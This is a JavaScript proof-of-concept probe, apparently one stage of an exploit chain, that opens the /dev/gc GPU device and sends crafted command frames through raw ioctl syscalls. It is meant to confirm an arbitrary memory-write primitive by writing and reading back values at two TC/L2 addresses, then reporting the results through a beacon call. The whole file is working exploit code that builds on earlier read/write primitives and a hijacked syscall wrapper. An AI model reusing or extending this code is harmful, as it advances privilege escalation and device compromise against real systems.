// probe356 — confirm the dst_sel=2 write is a real primitive: two different
// addresses and values, each written then read back via TC/L2.
//   A = 0xf800145000, value 0x11223344
//   B = 0xf800146000, value 0x55667788
const FRAME = 0xc0488131, READ = 0x40108129, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let a = 0, b = 0, w1 = -2, w2 = -2, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function tcread(lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, lo);
  write32(F + 0x14, hi);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function tcwrite(lo, hi, value) {
  zero(F);
  write32(F + 0x30, 0x80000000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0001000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x00000200); // dst_sel=2 TC/L2
  write32(F + 0x0c, lo);
  write32(F + 0x10, hi);
  write32(F + 0x14, value);
  write32(F + 0x18, 0xc0001000);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 7;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(x) { const s = native_context.stage.backing; return BigInt(stage_view.getUint32(x - s, true)) | (BigInt(stage_view.getUint32(x - s + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { tcwrite(0x00145000, 0x000000f8, 0x11223344); return [FR('wrA'), CL('c1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) { tcread(0x00145000, 0x000000f8); return [FR('rdA'), CL('c2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 3) return [RD('outA'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 4) { tcwrite(0x00146000, 0x000000f8, 0x55667788); return [FR('wrB'), CL('c4'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 5) { tcread(0x00146000, 0x000000f8); return [FR('rdB'), CL('c5'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  return [RD('outB'), { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { w1 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 2) return false;
  if (R === 3) { a = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 4) { w2 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 5) return false;
  b = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P356', `fd=${fd}|wA=${w1}|A=${h(a)}|wB=${w2}|B=${h(b)}|e${e}`);
}
